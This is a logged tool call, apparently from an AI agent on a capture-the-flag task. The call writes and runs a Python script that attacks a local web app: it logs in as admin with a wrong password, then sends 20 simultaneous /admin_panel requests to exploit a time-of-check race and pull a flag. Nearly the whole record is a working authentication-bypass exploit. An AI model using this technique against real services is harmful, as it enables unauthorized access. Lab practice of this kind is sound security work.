# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"TOCTOU 精准实验: login 发送完整 body 后不接收响应立即并发 admin_panel 访问 (角色写入窗口)","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"cat \u003e /tmp/t1.py \u003c\u003c'EOF'\nimport socket, threading, re\n\ndef recv_all(s, wait=1.0):\n    s.settimeout(wait)\n    data = b\"\"\n    try:\n        while True:\n            d = s.recv(65536)\n            if not d: break\n            data += d\n    except socket.timeout: pass\n    return data\n\ndef admin_probe(cookie):\n    s = socket.create_connection((\"127.0.0.1\",32881), timeout=5)\n    s.sendall(f\"GET /admin_panel HTTP/1.1\\r\\nHost: 127.0.0.1:32881\\r\\nCookie: session={cookie}\\r\\n\\r\\n\".encode())\n    d = recv_all(s, 0.8)\n    s.close()\n    body = d.split(b\"\\r\\n\\r\\n\",1)[-1]\n    return len(body), b\"errorModal\" in body, b\"flag{\" in body.lower()\n\nhits = 0\nfor rnd in range(20):\n    s = socket.create_connection((\"127.0.0.1\",32881), timeout=5)\n    body = \"username=admin\u0026password=wrongpw\"\n    s.sendall(f\"POST /login HTTP/1.1\\r\\nHost: 127.0.0.1:32881\\r\\nContent-Type: application/x-www-form-urlencoded\\r\\nContent-Length: {len(body)}\\r\\n\\r\\n{body}\".encode())\n    resp = recv_all(s, 1.2)\n    s.close()\n    m = re.search(rb\"Set-Cookie: session=([^;\\r\\n]+)\", resp)\n    if not m:\n        continue\n    ck = m.group(1).decode()\n    res = []\n    lock = threading.Lock()\n    barrier = threading.Barrier(20)\n    def hit(i):\n        barrier.wait()\n        r = admin_probe(ck)\n        with lock: res.append(r)\n    ts = [threading.Thread(target=hit, args=(i,)) for i in range(20)]\n    for t in ts: t.start()\n    for t in ts: t.join(4)\n    ok = [r for r in res if not r[1] and r[0] \u003e 4000]\n    flags = [r for r in res if r[2]]\n    if ok or flags:\n        print(f\"round {rnd}: HIT ok={len(ok)} flags={len(flags)} cookie={ck}\")\n        hits += 1\n        if flags:\n            print(\"FLAG FOUND!\")\n            break\nprint(\"total hits:\", hits, \"/20\")\nEOF\npython3 /tmp/t1.py"},"identifier":"post_auth_race_window"}
```

